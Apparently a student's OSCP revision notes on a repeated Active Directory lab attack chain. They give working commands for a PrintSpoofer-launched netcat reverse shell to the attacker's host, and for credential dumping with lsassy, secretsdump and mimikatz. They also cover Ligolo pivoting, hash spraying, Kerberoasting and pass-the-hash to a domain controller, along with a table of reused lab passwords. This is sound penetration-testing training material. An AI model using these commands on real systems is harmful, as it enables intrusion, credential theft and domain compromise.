## OSCP AD Sets — Common Pattern & Exam Revision Notes

---

### The Universal Attack Chain

Every single lab followed this exact skeleton:

```
WinRM foothold (given creds)
    → SeImpersonatePrivilege + PrintSpoofer → SYSTEM
        → Credential dump (lsassy / secretsdump / mimikatz)
            → Ligolo pivot to internal network
                → Hash spray / PTH to MS02
                    → More creds (SAM dump / Kerberoast / MSSQL)
                        → PTH to DC01 → proof.txt
```

You will almost certainly see this same spine in the exam. Internalize it.

---

### Phase-by-Phase Tips

**1. Initial foothold**

All three labs gave you `Eric.Wallows / EricLikesRunning800` — the exam will give you starting creds too. Your first two commands every time:

```bash
evil-winrm -i <target> -u '<user>' -p '<password>'
```

```powershell
whoami /priv
```

If you see `SeImpersonatePrivilege` — you're going to SYSTEM. Don't overthink it.

---

**2. Getting to SYSTEM**

Same technique across all three labs without exception:

```powershell
.\PrintSpoofer64.exe -c "nc64.exe <kali_ip> <port> -e powershell"
```

Always confirm `spoolsv` is running first (`ps | findstr spoolsv`). Then immediately add your user to local admins so you don't lose access:

```powershell
net localgroup Administrators <user> /add
```

---

**3. Credential dumping — run all three, every time**

Don't pick one and hope. Run all three in parallel:

```bash
# from kali — fastest, run immediately after getting admin
nxc smb <target> -u '<user>' -p '<pass>' -M lsassy

# remote SAM dump
impacket-secretsdump <domain>/<user>:"<pass>"@<target>
```

```powershell
# on target after SYSTEM shell
.\mimikatz.exe
privilege::debug
sekurlsa::logonpasswords
```

Also always check PSReadLine history — Lab C's pivoting password came entirely from here:

```powershell
type C:\Users\<user>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

---

**4. Pivoting — set this up early**

Don't wait until you need it. As soon as you have SYSTEM on MS01, get Ligolo running:

```bash
# kali
sudo ligolo-proxy -selfcert

# target
.\agent.exe -connect <kali_ip>:11601 -ignore-cert
```

```bash
# ligolo console
session → interface_create --name ligolo → start → route_add --name ligolo --route 10.10.x.0/24
```

The internal subnet is always a `10.10.x.0/24`. Nmap the range once the tunnel is up to find MS02 and DC01.

---

**5. Lateral movement — spray everything you have**

Build a `users.txt` and `hashes.txt` from everything dumped, then spray both internal hosts at once:

```bash
nxc winrm 10.10.x.140 10.10.x.142 -u users.txt -H hashes.txt -t 100 --continue-on-success
```

Something always hits. In all three labs one hash gave `Pwn3d!` on MS02 immediately.

---

**6. MS02 escalation — three possible paths**

The labs used a different MS02 escalation each time. Try all three:

|Lab|MS02 Path|
|---|---|
|A|`windows.old` SAM dump → `tom_admin` hash|
|B|MSSQL `xp_cmdshell` → PrintSpoofer → mimikatz|
|C|lsassy on MS02 → domain admin hash directly|

Check `windows.old` first (free win if it's there). Then check port 1433 for MSSQL. Then try lsassy again on MS02 with the new account.

---

**7. DC01 — always PTH, never brute**

In all three labs DC01 was reached purely by passing a hash. No cracking needed at this stage. Once you have a domain-level hash (or an account that turns out to have DC access like `tom_admin`), just:

```bash
evil-winrm -i <dc01_ip> -u 'administrator' -H '<hash>'
# or
nxc winrm <dc01_ip> -u 'administrator' -H '<hash>'
```

---

### What to Check at Every Machine

```
[ ] whoami /priv          — SeImpersonatePrivilege?
[ ] net user /domain      — who exists in the domain?
[ ] ps | findstr spoolsv  — PrintSpoofer viable?
[ ] PSReadLine history    — any passwords in past commands?
[ ] windows.old present?  — free SAM/SYSTEM dump
[ ] port 1433 open?       — MSSQL xp_cmdshell path
[ ] port 8000/8080?       — exposed web app / files
[ ] lsassy / secretsdump  — run both regardless
```

---

### Credentials Pattern Across All Labs

Every lab reused the same accounts and same weak passwords. Expect this on the exam:

|Password|Where it appeared|
|---|---|
|`December31`|MS01 local Administrator (Labs B, C)|
|`Diamond1`|web_svc Kerberoast (Lab B), lsassy (Lab A)|
|`Dolphin1`|sql_svc Kerberoast (Lab B)|
|`Freedom1`|support account (Labs B, C)|
|`EricLikesRunning800`|given starting cred (all labs)|

Service accounts (`sql_svc`, `web_svc`) always have crackable Kerberoast tickets with dictionary words. Run `GetUserSPNs` the moment you have any domain user account.

---

### Exam Day Checklist

```
[ ] Start nmap immediately on all targets in parallel
[ ] evil-winrm in with given creds → whoami /priv
[ ] PrintSpoofer → SYSTEM → add user to admins
[ ] lsassy + secretsdump + mimikatz on MS01
[ ] Check PSReadLine history
[ ] GetUserSPNs → Kerberoast → hashcat
[ ] Set up Ligolo BEFORE you need it
[ ] Nmap internal range once tunnel is up
[ ] Hash spray all accounts against all internal hosts
[ ] Check windows.old on MS02
[ ] Check port 1433 on MS02
[ ] PTH to DC01 with whatever domain hash you have
[ ] Read proof.txt — screenshot immediately
```

---

### The One Mental Model to Remember

Every machine gives you credentials. Every set of credentials opens the next machine. You are always just one credential dump away from the next hop. If you're stuck, you haven't dumped hard enough — run lsassy, secretsdump, mimikatz, and PSReadLine history before assuming you need to find a new exploit.